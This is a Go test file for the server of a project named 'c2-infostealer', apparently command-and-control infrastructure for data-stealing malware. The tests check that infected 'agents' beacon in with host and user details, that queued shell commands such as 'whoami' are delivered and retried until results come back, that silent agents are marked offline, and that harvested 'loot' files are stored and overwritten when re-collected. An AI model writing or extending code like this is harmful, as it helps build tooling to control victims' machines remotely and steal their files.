package server

import (
	"testing"

	"c2-infostealer/internal/protocol"
)

func beaconReq(id string, interval int) protocol.BeaconRequest {
	return protocol.BeaconRequest{ID: id, Info: protocol.SysInfo{Host: "host", User: "u", OS: "windows", Arch: "amd64", Interval: interval}}
}

func TestBeaconRetriesDeliveredCommandUntilResult(t *testing.T) {
	s, err := OpenStore(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	req := beaconReq("agent1", 10)
	if _, cmds := s.Beacon(req, 100); len(cmds) != 0 {
		t.Fatalf("expected no commands before queue, got %d", len(cmds))
	}
	cmd, ok := s.Queue("agent1", "shell", "whoami", 100)
	if !ok {
		t.Fatal("queue failed")
	}
	if _, cmds := s.Beacon(req, 110); len(cmds) != 1 || cmds[0].ID != cmd.ID {
		t.Fatalf("first delivery mismatch: %+v", cmds)
	}
	logs := s.Commands("agent1")
	if len(logs) != 1 || logs[0].Status != "delivered" || logs[0].Attempts != 1 {
		t.Fatalf("unexpected log after delivery: %+v", logs)
	}
	// No result posted before the next beacon: the command must be retried.
	if _, cmds := s.Beacon(req, 120); len(cmds) != 1 || cmds[0].ID != cmd.ID {
		t.Fatalf("expected retry, got %+v", cmds)
	}
	if logs := s.Commands("agent1"); logs[0].Attempts != 2 {
		t.Fatalf("expected attempts=2, got %d", logs[0].Attempts)
	}
	s.Result(protocol.Result{Agent: "agent1", ID: cmd.ID, Status: "ok", Output: "hi", ExitCode: 0}, 125)
	if logs := s.Commands("agent1"); logs[0].Status != "ok" || logs[0].Output != "hi" {
		t.Fatalf("result not recorded: %+v", logs[0])
	}
	if _, cmds := s.Beacon(req, 130); len(cmds) != 0 {
		t.Fatalf("completed command was resent: %+v", cmds)
	}
}

func TestBeaconGivesUpAfterMaxAttempts(t *testing.T) {
	s, err := OpenStore(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	req := beaconReq("agent2", 10)
	s.Beacon(req, 100)
	cmd, _ := s.Queue("agent2", "shell", "whoami", 100)
	for i := range 3 {
		if _, cmds := s.Beacon(req, int64(110+i)); len(cmds) != 1 || cmds[0].ID != cmd.ID {
			t.Fatalf("attempt %d not delivered: %+v", i+1, cmds)
		}
	}
	if _, cmds := s.Beacon(req, 130); len(cmds) != 0 {
		t.Fatalf("expected no more deliveries, got %+v", cmds)
	}
	logs := s.Commands("agent2")
	if logs[0].Status != "error" || logs[0].Attempts != 3 {
		t.Fatalf("expected error after 3 attempts, got %+v", logs[0])
	}
}

func TestMarkOfflineUsesBeaconInterval(t *testing.T) {
	s, err := OpenStore(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	req := beaconReq("agent3", 120)
	s.Beacon(req, 1000)
	s.MarkOffline(1200)
	if snap, _ := s.AgentSnapshot("agent3"); !snap.Online {
		t.Fatal("agent with 120s interval marked offline too early")
	}
	s.MarkOffline(1300)
	if snap, _ := s.AgentSnapshot("agent3"); snap.Online {
		t.Fatal("agent should be offline after 2x interval")
	}
}

func TestLootOverwriteAndDelete(t *testing.T) {
	s, err := OpenStore(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	s.Beacon(beaconReq("agent4", 10), 100)
	meta := protocol.LootMeta{Agent: "agent4", Path: "files/a.txt", Kind: "file", SHA256: "x"}
	first, err := s.AddLoot(meta, []byte("one"), 100)
	if err != nil {
		t.Fatal(err)
	}
	second, err := s.AddLoot(meta, []byte("two-two"), 101)
	if err != nil {
		t.Fatal(err)
	}
	if first.ID != second.ID {
		t.Fatalf("reharvest should overwrite existing loot, got ids %d and %d", first.ID, second.ID)
	}
	if loot := s.Loot("agent4"); len(loot) != 1 || loot[0].Size != 7 {
		t.Fatalf("unexpected loot state: %+v", loot)
	}
	if !s.DeleteAgent("agent4") {
		t.Fatal("delete failed")
	}
	if snap, ok := s.AgentSnapshot("agent4"); ok {
		t.Fatalf("agent still present: %+v", snap)
	}
}
